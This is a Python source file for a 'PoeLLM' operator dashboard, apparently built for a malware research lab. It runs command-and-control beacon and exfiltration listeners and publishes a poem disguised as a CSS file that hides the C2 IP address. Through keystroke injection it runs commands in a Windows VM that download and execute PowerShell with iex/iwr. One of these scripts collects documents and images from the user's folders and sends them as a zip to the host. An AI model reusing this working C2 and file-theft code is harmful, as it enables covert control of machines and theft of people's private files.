#!/usr/bin/env python3
"""PoeLLM operator dashboard.

A single-file, stdlib-only control plane for the PoeLLM lab. It ties together
the dead-drop poem, the C2, and the Windows 11 VM (`win115`) so an operator can:

  * edit / upload the poem (`dash.css`) and see the C2 IP it resolves to
    (the four anchors + the word->byte dictionary, order 3,4,1,2);
  * "ban" the C2 on the host side (blackhole the beacon/exfil listeners) and
    watch an implant lose its C2;
  * test rotation inside `win115` - change the poem, let the implant re-resolve,
    and read back the new IP it now points at;
  * collect a zip of selected file types (docx / pptx / ppt / pdf / images)
    from the VM's user folders, delivered straight to this dashboard.

It serves the dead-drop tree itself, so the guest resolves against *this*
dashboard:

    http://<host-lan-ip>:8890/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css

The guest (no Guest Additions here) is driven with `VBoxManage
keyboardputscancode` / `keyboardputfile` and read back with `screenshotpng` +
Windows OCR, exactly like the manual exfil in the report.

Run:  python dashboard.py        then open  http://127.0.0.1:8890/
"""
from __future__ import annotations

import importlib.util
import json
import re
import socket
import socketserver
import subprocess
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

# ---------------------------------------------------------------- config ----
HERE = Path(__file__).resolve().parent


def _lab_root(here: Path) -> Path:
    """The lab repo dir (the one holding dist/poellm-implant-kali), whether
    c2-host sits beside the repo or inside it."""
    for cand in (here.parent, here.parent / "poellm-lab"):
        if (cand / "dist" / "poellm-implant-kali").is_dir():
            return cand
    return here.parent


LAB = _lab_root(HERE)
IMPLANT_DIR = LAB / "dist" / "poellm-implant-kali"
DROP_DIR = (LAB / "lab" / "dropbox" / "www" / "ejejejdfbbebe"
            / "nodejs.org" / "refs" / "heads" / "main" / "static")
DASH = DROP_DIR / "dash.css"
DASH_MIRROR = IMPLANT_DIR / "dash.css"
RECV = HERE / "received"
C2LOG = HERE / "c2.log"
RECV.mkdir(exist_ok=True)

VBOX = Path(r"C:\Program Files\Oracle\VirtualBox\VBoxManage.exe")
VM = "win115"

HTTP_PORT = 8890
BEACON_PORT = 3778
EXFIL_PORT = 9999
DROP_URL_PREFIX = "/ejejejdfbbebe/nodejs.org/refs/heads/main/static"

# -------------------------------------------------------------- resolver ----
_spec = importlib.util.spec_from_file_location("poellm_resolver", IMPLANT_DIR / "resolver.py")
resolver = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(resolver)

# same anchor replacement rules rotate.py uses, with correct groups.
ANCHOR_RULES = {
    1: re.compile(r"(in the silent hum of[^,]*, )([A-Za-z][A-Za-z'-]*)", re.I),
    2: re.compile(r"(each pulse of\s.*?)([A-Za-z][A-Za-z'-]*)(\s+threading)", re.I),
    3: re.compile(r"(beyond the wall of[^,]*, )([A-Za-z][A-Za-z'-]*)", re.I),
    4: re.compile(r"([A-Za-z][A-Za-z'-]*)(\s+of distant servers)", re.I),
}


def set_word(text: str, anchor: int, word: str) -> str:
    rx = ANCHOR_RULES[anchor]
    if anchor == 2:
        new, n = rx.subn(lambda m: m.group(1) + word + m.group(3), text, count=1)
    elif anchor == 4:
        new, n = rx.subn(lambda m: word + m.group(2), text, count=1)
    else:
        new, n = rx.subn(lambda m: m.group(1) + word, text, count=1)
    if not n:
        raise ValueError(f"anchor {anchor} pattern did not match the poem")
    return new


def resolve_text(text: str) -> dict:
    words = resolver.extract_poem_phrase_field(text)
    octets = [resolver.to_octet(words[a]) for a in resolver.ORDER]
    ip = ".".join(str(o) for o in octets)
    return {
        "ip": ip,
        "words": {str(a): words[a] for a in (1, 2, 3, 4)},
        "octets": {str(a): resolver.to_octet(words[a]) for a in (1, 2, 3, 4)},
        "order": list(resolver.ORDER),
    }


# byte -> word (the dictionary is 1:1). Resolved IP = ORDER(3,4,1,2) bytes,
# i.e. anchor3.anchor4.anchor1.anchor2 == a.b.c.d.
BYTE_WORD = {v: k for k, v in resolver.DICTIONARY.items()}
OCTET_VALUES = sorted(resolver.DICTIONARY.values())


def ip_to_words(ip: str) -> dict:
    """Reverse-map an IPv4 into the four anchor words, or explain what's missing."""
    parts = ip.strip().split(".")
    if len(parts) != 4 or not all(p.isdigit() and 0 <= int(p) <= 255 for p in parts):
        raise ValueError(f"{ip!r} is not a valid IPv4 address")
    a, b, c, d = (int(p) for p in parts)
    want = {3: a, 4: b, 1: c, 2: d}          # matched to ORDER (3,4,1,2)
    words, missing = {}, []
    for anc, val in want.items():
        w = BYTE_WORD.get(val)
        (words.__setitem__(anc, w) if w else missing.append(val))
    if missing:
        raise ValueError(
            "no dictionary word for octet(s) " + ", ".join(map(str, sorted(set(missing))))
            + ". Usable octets: " + ", ".join(map(str, OCTET_VALUES))
        )
    return words


# ------------------------------------------------------------- firewall ----
def host_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


HOST_IP = host_ip()
SUPPORT_PATH = f"{DROP_URL_PREFIX}/dash.css"
SUPPORT_URL = f"http://{HOST_IP}:{HTTP_PORT}{SUPPORT_PATH}"

STATE = {"banned": False, "note": "", "guest_ip": None}
PAYLOADS: dict[str, bytes] = {}
LOCK = threading.Lock()


def log(msg: str) -> None:
    line = f"{time.strftime('%Y-%m-%dT%H:%M:%S')} {msg}"
    print(line, flush=True)
    try:
        with C2LOG.open("a", encoding="utf-8") as f:
            f.write(line + "\n")
    except OSError:
        pass


def tail_log(n: int = 40) -> list[str]:
    if not C2LOG.exists():
        return []
    return C2LOG.read_text(encoding="utf-8", errors="replace").splitlines()[-n:]


# ---------------------------------------------------------- C2 listeners ----
class _TCP(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


class Beacon(socketserver.StreamRequestHandler):
    def handle(self):
        ip = self.client_address[0]
        if STATE["banned"]:
            log(f"[beacon] BLOCKED by host-side ban from {ip}")
            return
        for raw in self.rfile:
            log(f"[beacon] {ip}: {raw.decode('utf-8', 'replace').strip()}")


class Exfil(socketserver.StreamRequestHandler):
    def handle(self):
        ip = self.client_address[0]
        head = self.rfile.read(8)
        if len(head) < 8:
            return
        if STATE["banned"]:
            log(f"[exfil] BLOCKED by host-side ban from {ip}")
            return
        n = int.from_bytes(head, "big")
        data = bytearray()
        while len(data) < n:
            chunk = self.rfile.read(n - len(data))
            if not chunk:
                break
            data += chunk
        ext = "zip" if bytes(data[:2]) == b"PK" else "tgz"
        f = RECV / f"loot-{int(time.time())}.{ext}"
        f.write_bytes(bytes(data))
        log(f"[exfil] {ip} -> {f.name} ({n} bytes)")


def serve_tcp(port: int, handler) -> None:
    try:
        _TCP(("0.0.0.0", port), handler).serve_forever()
    except OSError as e:
        log(f"[c2] cannot bind :{port} ({e}); is c2_host.py already running?")


# ------------------------------------------------------- guest plumbing ----
WIN_R = ["e0", "5b", "13", "e0", "db", "93"]   # Win+R
ENTER = ["1c", "9c"]                            # Enter
TMP = Path(tempfile.gettempdir()) / "labserve"
TMP.mkdir(exist_ok=True)

OCR_PS = r'''param([string]$Path)
Add-Type -AssemblyName System.Runtime.WindowsRuntime
$asTaskGeneric = ([System.WindowsRuntimeSystemExtensions].GetMethods() | Where-Object {
    $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]
function Await($op, $t) { $m = $asTaskGeneric.MakeGenericMethod($t); $t2 = $m.Invoke($null, @($op)); $t2.Wait(-1) | Out-Null; return $t2.Result }
[Windows.Storage.StorageFile, Windows.Storage, ContentType = WindowsRuntime] | Out-Null
[Windows.Graphics.Imaging.BitmapDecoder, Windows.Graphics.Imaging, ContentType = WindowsRuntime] | Out-Null
[Windows.Media.Ocr.OcrEngine, Windows.Media.Ocr, ContentType = WindowsRuntime] | Out-Null
$file = Await ([Windows.Storage.StorageFile]::GetFileFromPathAsync($Path)) ([Windows.Storage.StorageFile])
$stream = Await ($file.OpenAsync([Windows.Storage.FileAccessMode]::Read)) ([Windows.Storage.Streams.IRandomAccessStream])
$decoder = Await ([Windows.Graphics.Imaging.BitmapDecoder]::CreateAsync($stream)) ([Windows.Graphics.Imaging.BitmapDecoder])
$bitmap = Await ($decoder.GetSoftwareBitmapAsync()) ([Windows.Graphics.Imaging.SoftwareBitmap])
$engine = [Windows.Media.Ocr.OcrEngine]::TryCreateFromUserProfileLanguages()
$result = Await ($engine.RecognizeAsync($bitmap)) ([Windows.Media.Ocr.OcrResult])
Write-Output $result.Text
'''


def _vbox(*args: str, timeout: int = 60):
    return subprocess.run([str(VBOX), *args], capture_output=True, text=True, timeout=timeout)


def run_in_guest(cmdline: str) -> str:
    """Open the guest Run dialog and type a one-line command (<=260 chars)."""
    f = TMP / "run_cmd.txt"
    f.write_text(cmdline, encoding="utf-8")
    _vbox("controlvm", VM, "keyboardputscancode", *WIN_R)
    time.sleep(2.0)
    _vbox("controlvm", VM, "keyboardputfile", str(f))
    time.sleep(1.0)
    _vbox("controlvm", VM, "keyboardputscancode", *ENTER)
    return cmdline


def guest_ocr(wait: float = 9.0) -> str:
    time.sleep(wait)
    png = TMP / "shot.png"
    _vbox("controlvm", VM, "screenshotpng", str(png))
    ocr = TMP / "ocr.ps1"
    ocr.write_text(OCR_PS, encoding="utf-8")
    r = subprocess.run(["powershell", "-NoProfile", "-File", str(ocr), "-Path", str(png)],
                       capture_output=True, text=True, timeout=90)
    return (r.stdout or "").strip()


def payload_url(name: str) -> str:
    return f"http://{HOST_IP}:{HTTP_PORT}/payload/{name}"


def serve_payload(name: str, body: str) -> str:
    with LOCK:
        PAYLOADS[name] = body.encode("utf-8")
    return payload_url(name)


# ------------------------------------------------------- payload builder ----
IMG_EXT = ["png", "jpg", "jpeg", "gif", "bmp", "webp", "tif", "tiff", "svg", "heic", "avif"]
DOC_EXT = ["docx", "doc", "pptx", "ppt", "xlsx", "xls", "pdf"]

COLLECT_PS = r'''$ErrorActionPreference = 'SilentlyContinue'
$exts = @(__EXTS__)
$roots = @("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads","$env:USERPROFILE\Pictures","$env:USERPROFILE\Videos")
$stage = Join-Path $env:TEMP 'loot'
Remove-Item $stage -Recurse -Force
New-Item -ItemType Directory -Path $stage | Out-Null
$files = Get-ChildItem $roots -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $exts -contains $_.Extension.TrimStart('.').ToLower() }
$i = 0
foreach ($f in $files) { $i++; Copy-Item $f.FullName (Join-Path $stage ('{0:d4}_{1}' -f $i, $f.Name)) -ErrorAction SilentlyContinue }
Write-Host ("collected {0} files" -f $i)
$zip = Join-Path $env:TEMP 'loot.zip'
Remove-Item $zip -Force
Compress-Archive -Path (Join-Path $stage '*') -DestinationPath $zip -Force
$b = [IO.File]::ReadAllBytes($zip)
$n = [BitConverter]::GetBytes([int64]$b.Length); [Array]::Reverse($n)
$c = New-Object Net.Sockets.TcpClient('__HOST__', __PORT__)
$s = $c.GetStream(); $s.Write($n, 0, 8); $s.Write($b, 0, $b.Length); $s.Flush(); $c.Close()
Write-Host ("sent {0} bytes" -f $b.Length)
'''

RESOLVE_PS = r'''$env:SUPPORT_URL = "__SUPPORT__"
$p = Join-Path $env:USERPROFILE 'Downloads\poem.exe'
if (Test-Path $p) {
  $out = (& $p --resolve-only) -join ' '
  Write-Host ("resolved: " + $out)
  if ($out -match '(\d{1,3}(?:\.\d{1,3}){3})') {
    try { Invoke-WebRequest ("__CALLBACK__?ip=" + $matches[1]) -UseBasicParsing | Out-Null } catch {}
  }
} else { Write-Host 'NO-POEM-EXE in Downloads' }
'''


# ---------------------------------------------------------------- HTTP -----
class Handler(BaseHTTPRequestHandler):
    server_version = "PoeLLM-dashboard"

    def log_message(self, *a):
        pass

    # ---- helpers
    def _send(self, code: int, body: bytes, ctype: str = "application/json") -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def _json(self, obj, code: int = 200) -> None:
        self._send(code, json.dumps(obj).encode("utf-8"))

    def _body(self) -> dict:
        n = int(self.headers.get("Content-Length") or 0)
        if not n:
            return {}
        try:
            return json.loads(self.rfile.read(n).decode("utf-8"))
        except (ValueError, UnicodeDecodeError):
            return {}

    # ---- routing
    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path == "/":
            return self._send(200, PAGE.encode("utf-8"), "text/html; charset=utf-8")
        if path == "/api/state":
            return self._json(self.state())
        if path == "/api/log":
            return self._json({"lines": tail_log(60)})
        if path == "/api/guest_resolve":
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            ip = (q.get("ip") or [""])[0]
            if ip:
                STATE["guest_ip"] = ip
                log(f"[rotate] {VM} resolved poem -> {ip}")
            return self._json({"ok": True, "ip": ip})
        if path.startswith("/payload/"):
            with LOCK:
                body = PAYLOADS.get(path[len("/payload/"):])
            if body is None:
                return self.send_error(404)
            return self._send(200, body, "text/plain; charset=utf-8")
        if path.startswith("/files/"):
            return self._file(RECV / path[len("/files/"):])
        if path.startswith(DROP_URL_PREFIX + "/"):
            return self._file(DROP_DIR / path[len(DROP_URL_PREFIX) + 1:])
        if path == DROP_URL_PREFIX:
            return self._file(DASH)
        self.send_error(404)

    def _file(self, p: Path) -> None:
        try:
            if not p.resolve().is_relative_to(RECV.resolve()) and not p.resolve().is_relative_to(DROP_DIR.resolve()):
                return self.send_error(403)
            if not p.is_file():
                return self.send_error(404)
            data = p.read_bytes()
        except (OSError, ValueError):
            return self.send_error(404)
        ctype = "text/css" if p.suffix == ".css" else "application/octet-stream"
        self._send(200, data, ctype)

    def do_POST(self):
        path = self.path.split("?", 1)[0]
        body = self._body()
        try:
            if path == "/api/poem":
                return self._json(self.save_poem(body))
            if path == "/api/setip":
                return self._json(self.set_ip(body))
            if path == "/api/ban":
                return self._json(self.set_ban(body))
            if path == "/api/collect":
                return self._json(self.collect(body))
            if path == "/api/rotate":
                return self._json(self.rotate(body))
        except Exception as e:  # keep the dashboard alive; report the error
            log(f"[dashboard] error on {path}: {e!r}")
            return self._json({"ok": False, "error": str(e)}, 500)
        self.send_error(404)

    # ---- API impl
    def state(self) -> dict:
        text = DASH.read_text(encoding="utf-8") if DASH.exists() else ""
        info = {}
        try:
            info = resolve_text(text)
        except resolver.ResolutionError as e:
            info = {"error": str(e)}
        files = sorted(RECV.glob("*"), key=lambda p: p.stat().st_mtime, reverse=True)
        return {
            "host_ip": HOST_IP,
            "vm": VM,
            "http_port": HTTP_PORT,
            "exfil_port": EXFIL_PORT,
            "beacon_port": BEACON_PORT,
            "support_url": SUPPORT_URL,
            "dash_path": str(DASH),
            "banned": STATE["banned"],
            "poem": text,
            "resolution": info,
            "dictionary": resolver.DICTIONARY,
            "anchors": resolver.ANCHORS,
            "img_ext": IMG_EXT,
            "doc_ext": DOC_EXT,
            "files": [{"name": p.name, "size": p.stat().st_size,
                       "mtime": int(p.stat().st_mtime)} for p in files],
            "log": tail_log(40),
        }

    def save_poem(self, body: dict) -> dict:
        text = body.get("text")
        if text is None and body.get("word") and body.get("anchor"):
            text = set_word(DASH.read_text(encoding="utf-8"), int(body["anchor"]), body["word"])
        if not text:
            return {"ok": False, "error": "no poem text provided"}
        info = resolve_text(text)          # validates before writing
        DASH.write_text(text, encoding="utf-8")
        if DASH_MIRROR.parent.exists():
            DASH_MIRROR.write_text(text, encoding="utf-8")
        log(f"[poem] published; resolves -> {info['ip']}")
        return {"ok": True, "resolution": info}

    def set_ip(self, body: dict) -> dict:
        ip = (body.get("ip") or "").strip()
        try:
            words = ip_to_words(ip)
        except ValueError as e:
            return {"ok": False, "error": str(e)}
        text = DASH.read_text(encoding="utf-8")
        try:
            for anc in (1, 2, 3, 4):
                text = set_word(text, anc, words[anc])
        except ValueError as e:
            return {"ok": False, "error": str(e)}
        info = resolve_text(text)          # validate before writing
        if info["ip"] != ip:
            return {"ok": False, "error": f"resolved {info['ip']} != {ip}"}
        DASH.write_text(text, encoding="utf-8")
        if DASH_MIRROR.parent.exists():
            DASH_MIRROR.write_text(text, encoding="utf-8")
        log(f"[poem] set C2 -> {info['ip']} (anchors {words})")
        return {"ok": True, "resolution": info}

    def set_ban(self, body: dict) -> dict:
        STATE["banned"] = bool(body.get("on"))
        log(f"[c2] host-side ban {'ENGAGED' if STATE['banned'] else 'LIFTED'}")
        return {"ok": True, "banned": STATE["banned"]}

    def collect(self, body: dict) -> dict:
        exts = [e.lower().lstrip(".") for e in body.get("exts") or []]
        if body.get("group") == "images":
            exts = IMG_EXT
        if body.get("group") == "docs":
            exts = DOC_EXT
        if not exts:
            return {"ok": False, "error": "no file types selected"}
        ps = (COLLECT_PS
              .replace("__EXTS__", ", ".join(f"'{e}'" for e in exts))
              .replace("__HOST__", HOST_IP)
              .replace("__PORT__", str(EXFIL_PORT)))
        url = serve_payload("collect.txt", ps)
        cmd = f'powershell -noexit -Command "iex((iwr {url} -UseBasicParsing).Content)"'
        run_in_guest(cmd)
        log(f"[collect] injected to {VM}: {', '.join(exts)}")
        return {"ok": True, "exts": exts, "payload": url, "cmd": cmd}

    def rotate(self, body: dict) -> dict:
        STATE["guest_ip"] = None
        ps = (RESOLVE_PS
              .replace("__SUPPORT__", SUPPORT_URL)
              .replace("__CALLBACK__", f"http://{HOST_IP}:{HTTP_PORT}/api/guest_resolve"))
        url = serve_payload("resolve.txt", ps)
        cmd = f'powershell -noexit -Command "iex((iwr {url} -UseBasicParsing).Content)"'
        run_in_guest(cmd)
        deadline = time.time() + float(body.get("wait", 15))
        while time.time() < deadline and not STATE["guest_ip"]:
            time.sleep(0.5)
        text = guest_ocr(2)          # a screenshot for visual confirmation
        try:
            expected = resolve_text(DASH.read_text(encoding="utf-8"))["ip"]
        except (OSError, resolver.ResolutionError):
            expected = None
        log(f"[rotate] guest -> {STATE['guest_ip'] or '(no callback)'} (expected {expected})")
        return {"ok": True, "guest_ip": STATE["guest_ip"], "expected": expected,
                "ocr": text, "support_url": SUPPORT_URL}


# ------------------------------------------------------------------ page ----
PAGE = r"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>PoeLLM dashboard</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
 :root{--bg:#0e1117;--panel:#161b22;--line:#30363d;--fg:#e6edf3;--mut:#8b949e;--acc:#2f81f7;--ok:#3fb950;--bad:#f85149;--warn:#d29922}
 *{box-sizing:border-box} body{margin:0;background:var(--bg);color:var(--fg);font:14px/1.5 Consolas,Menlo,monospace}
 header{padding:14px 20px;border-bottom:1px solid var(--line);display:flex;gap:18px;flex-wrap:wrap;align-items:center}
 header h1{font-size:15px;margin:0;color:var(--acc);letter-spacing:.5px}
 .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(360px,1fr));gap:14px;padding:14px 20px 40px}
 .card{background:var(--panel);border:1px solid var(--line);border-radius:8px;padding:14px}
 .card h2{font-size:13px;margin:0 0 10px;color:var(--mut);text-transform:uppercase;letter-spacing:1px}
 .kv{display:flex;justify-content:space-between;gap:10px;padding:2px 0}
 .kv b{color:var(--fg);font-weight:600}
 textarea{width:100%;height:150px;background:#0b0f14;color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:8px;font:12px/1.5 Consolas,monospace;resize:vertical}
 select,button{background:#21262d;color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 10px;font:13px Consolas,monospace;cursor:pointer}
 button.primary{background:var(--acc);border-color:var(--acc);color:#fff}
 button.danger{background:var(--bad);border-color:var(--bad);color:#fff}
 button.ok{background:var(--ok);border-color:var(--ok);color:#04170a}
 button:disabled{opacity:.5;cursor:not-allowed}
 .row{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin:8px 0}
 .ip{font-size:20px;color:var(--warn);font-weight:700}
 .pill{padding:2px 9px;border-radius:20px;font-size:12px;border:1px solid var(--line)}
 .pill.up{color:var(--ok);border-color:var(--ok)} .pill.banned{color:var(--bad);border-color:var(--bad)}
 table{width:100%;border-collapse:collapse;font-size:12px} td,th{border-bottom:1px solid var(--line);padding:4px 6px;text-align:left}
 pre{background:#0b0f14;border:1px solid var(--line);border-radius:6px;padding:8px;max-height:180px;overflow:auto;font-size:12px;white-space:pre-wrap;margin:0}
 label.chk{display:inline-flex;gap:6px;align-items:center;margin:2px 10px 2px 0}
 .mut{color:var(--mut)} .ok{color:var(--ok)} .bad{color:var(--bad)}
</style></head><body>
<header>
  <h1>PoeLLM dashboard</h1>
  <span class="mut">host <b id="h_ip">?</b> · vm <b id="h_vm">?</b></span>
  <span>Resolved C2 <span class="ip" id="h_ip_c2">?</span></span>
  <span id="h_ban" class="pill">?</span>
</header>
<div class="grid">

  <div class="card">
    <h2>Poem / dead drop</h2>
    <div class="row"><span class="mut">support URL</span><code id="h_support" style="font-size:12px"></code></div>
    <div class="row">
      <label class="mut">anchor word</label>
      <select id="an"></select>
      <select id="w"></select>
      <button onclick="setWord()">Apply word</button>
    </div>
    <div class="row">
      <label class="mut">set C2 IP</label>
      <input id="setip" placeholder="92.119.165.74" style="width:150px;background:#0b0f14;color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 8px;font:13px Consolas,monospace">
      <button class="primary" onclick="setIp()">Apply IP</button>
      <span class="mut" style="font-size:12px">octet &rarr; anchor word (order 3,4,1,2)</span>
    </div>
    <textarea id="poem"></textarea>
    <div class="row">
      <button class="primary" onclick="savePoem()">Save &amp; publish</button>
      <button onclick="document.getElementById('up').click()">Upload poem (.css / .txt)</button>
      <input type="file" id="up" style="display:none" onchange="uploadPoem(this)">
      <button onclick="load()">Revert</button>
    </div>
    <table id="words"></table>
    <div id="poem_msg" class="mut" style="margin-top:6px"></div>
  </div>

  <div class="card">
    <h2>C2 host-side ban</h2>
    <div class="row">
      <button class="danger" onclick="ban(true)">Ban C2 (blackhole)</button>
      <button class="ok" onclick="ban(false)">Lift ban</button>
    </div>
    <div class="mut">When banned, the beacon/exfil listeners on ports 3778/9999 drop in-flight
      traffic and log it as BLOCKED — the implant loses its C2 without any change on the VM.</div>
    <h2 style="margin-top:14px">Rotation test in win115</h2>
    <div class="mut">Runs <code>poem.exe --resolve-only</code> inside the VM against this
      dashboard's poem, then reads the screen back with OCR.</div>
    <div class="row"><button class="primary" onclick="rotate()">Test rotation in win115</button>
      <span id="rot_ip" class="mut"></span></div>
    <pre id="rot_out">(no run yet)</pre>
  </div>

  <div class="card">
    <h2>Collect from win115</h2>
    <div class="mut">Zips the selected types from Desktop/Documents/Downloads/Pictures/Videos and ships the zip here.</div>
    <div style="margin:8px 0">
      <label class="chk"><input type="checkbox" class="ext doc" value="docx" checked>docx</label>
      <label class="chk"><input type="checkbox" class="ext doc" value="pptx" checked>pptx</label>
      <label class="chk"><input type="checkbox" class="ext doc" value="ppt">ppt</label>
      <label class="chk"><input type="checkbox" class="ext doc" value="xlsx">xlsx</label>
      <label class="chk"><input type="checkbox" class="ext doc" value="pdf" checked>pdf</label>
      <label class="chk"><input type="checkbox" class="ext img" value="png" checked>png</label>
      <label class="chk"><input type="checkbox" class="ext img" value="jpg" checked>jpg</label>
      <label class="chk"><input type="checkbox" class="ext img" value="avif" checked>avif</label>
      <label class="chk"><input type="checkbox" class="ext img" value="webp">webp</label>
    </div>
    <div class="row">
      <button class="primary" onclick="collect('docs')">Collect documents</button>
      <button class="primary" onclick="collect('images')">Collect images</button>
      <button class="primary" onclick="collect('sel')">Collect selected</button>
    </div>
    <pre id="col_out">(no run yet)</pre>
  </div>

  <div class="card">
    <h2>Received files</h2>
    <table id="files"></table>
  </div>

  <div class="card">
    <h2>C2 log</h2>
    <pre id="log"></pre>
  </div>

</div>
<script>
let S={};
async function api(path,body){
  const r=await fetch(path,body?{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)}:undefined);
  return r.json();
}
async function load(){
  S=await api('/api/state');
  h_ip.textContent=S.host_ip; h_vm.textContent=S.vm;
  h_support.textContent=S.support_url;
  poem.value=S.poem;
  const res=S.resolution||{};
  h_ip_c2.textContent=res.ip||('ERR '+(res.error||''));
  const b=h_ban; b.textContent=S.banned?'C2 BANNED':'C2 up'; b.className='pill '+(S.banned?'banned':'up');
  const an=document.getElementById('an'); an.innerHTML='';
  for(const k of [1,2,3,4]){const o=document.createElement('option');o.value=k;o.textContent='anchor '+k+' — '+S.anchors[k];an.appendChild(o);}
  const w=document.getElementById('w'); w.innerHTML='';
  for(const k in S.dictionary){const o=document.createElement('option');o.value=k;o.textContent=k+' ('+S.dictionary[k]+')';w.appendChild(o);}
  if(res.words){let rows='<tr><th>anchor</th><th>word</th><th>byte</th></tr>';
    for(const a of [1,2,3,4]) rows+=`<tr><td>${a}</td><td>${res.words[a]||''}</td><td>${res.octets[a]!==undefined?res.octets[a]:''}</td></tr>`;
    rows+=`<tr><td class="mut">order</td><td colspan="2" class="mut">${(res.order||[]).join(', ')} &rarr; ${res.ip||''}</td></tr>`;
    document.getElementById('words').innerHTML=rows;}
  let fr='<tr><th>file</th><th>size</th><th>date</th><th></th></tr>';
  for(const f of S.files) fr+=`<tr><td>${f.name}</td><td>${f.size}</td><td class="mut">${fmt(f.mtime)}</td><td><a href="/files/${f.name}">download</a></td></tr>`;
  document.getElementById('files').innerHTML=fr;
  document.getElementById('log').textContent=S.log.join('\n');
}
async function savePoem(){
  const r=await api('/api/poem',{text:poem.value});
  poem_msg.textContent = r.ok? ('published → '+(r.resolution?r.resolution.ip:'')) : ('error: '+r.error);
  poem_msg.className = r.ok?'ok':'bad'; await load();
}
async function setWord(){
  const r=await api('/api/poem',{anchor:+an.value, word:w.value});
  poem_msg.textContent = r.ok? ('anchor '+an.value+' → '+w.value+' ; C2 '+(r.resolution?r.resolution.ip:'')) : ('error: '+r.error);
  poem_msg.className = r.ok?'ok':'bad'; await load();
}
function fmt(t){ if(!t) return ''; const d=new Date(t*1000); const p=n=>String(n).padStart(2,'0');
  return d.getFullYear()+'-'+p(d.getMonth()+1)+'-'+p(d.getDate())+' '+p(d.getHours())+':'+p(d.getMinutes()); }
async function setIp(){
  const r=await api('/api/setip',{ip:document.getElementById('setip').value});
  poem_msg.textContent = r.ok? ('C2 set → '+(r.resolution?r.resolution.ip:'')) : ('error: '+r.error);
  poem_msg.className = r.ok?'ok':'bad'; await load();
}
function uploadPoem(inp){
  const f=inp.files[0]; if(!f) return;
  const rd=new FileReader(); rd.onload=e=>{poem.value=e.target.result; savePoem();}; rd.readAsText(f);
}
async function ban(on){ const r=await api('/api/ban',{on}); await load(); }
async function rotate(){
  rot_ip.textContent='running (injecting into the VM + OCR)…'; rot_out.textContent='';
  const r=await api('/api/rotate',{wait:11});
  rot_ip.innerHTML=r.guest_ip?('guest resolved <b class="ok">'+r.guest_ip+'</b>'):'<span class="bad">could not parse an IP</span>';
  rot_out.textContent=r.ocr||''; await load();
}
async function collect(group){
  const exts=[...document.querySelectorAll('.ext')].filter(c=>c.checked).map(c=>c.value);
  col_out.textContent='injecting collector into the VM…';
  const r=await api('/api/collect',{group:group,exts:exts});
  col_out.textContent = r.ok? ('payload: '+r.payload+'\ninjected command:\n'+r.cmd+'\n\nwaiting for the zip on :'+S.exfil_port+' … check Received files') : ('error: '+r.error);
  setTimeout(load, 15000);
}
load(); setInterval(load, 10000);
</script></body></html>
"""


def main() -> None:
    log(f"[dashboard] start; host={HOST_IP} vm={VM} poem={DASH}")
    for p, h in ((BEACON_PORT, Beacon), (EXFIL_PORT, Exfil)):
        threading.Thread(target=serve_tcp, args=(p, h), daemon=True).start()
    srv = ThreadingHTTPServer(("0.0.0.0", HTTP_PORT), Handler)
    log(f"[dashboard] http://127.0.0.1:{HTTP_PORT}/  (guest: {SUPPORT_URL})")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
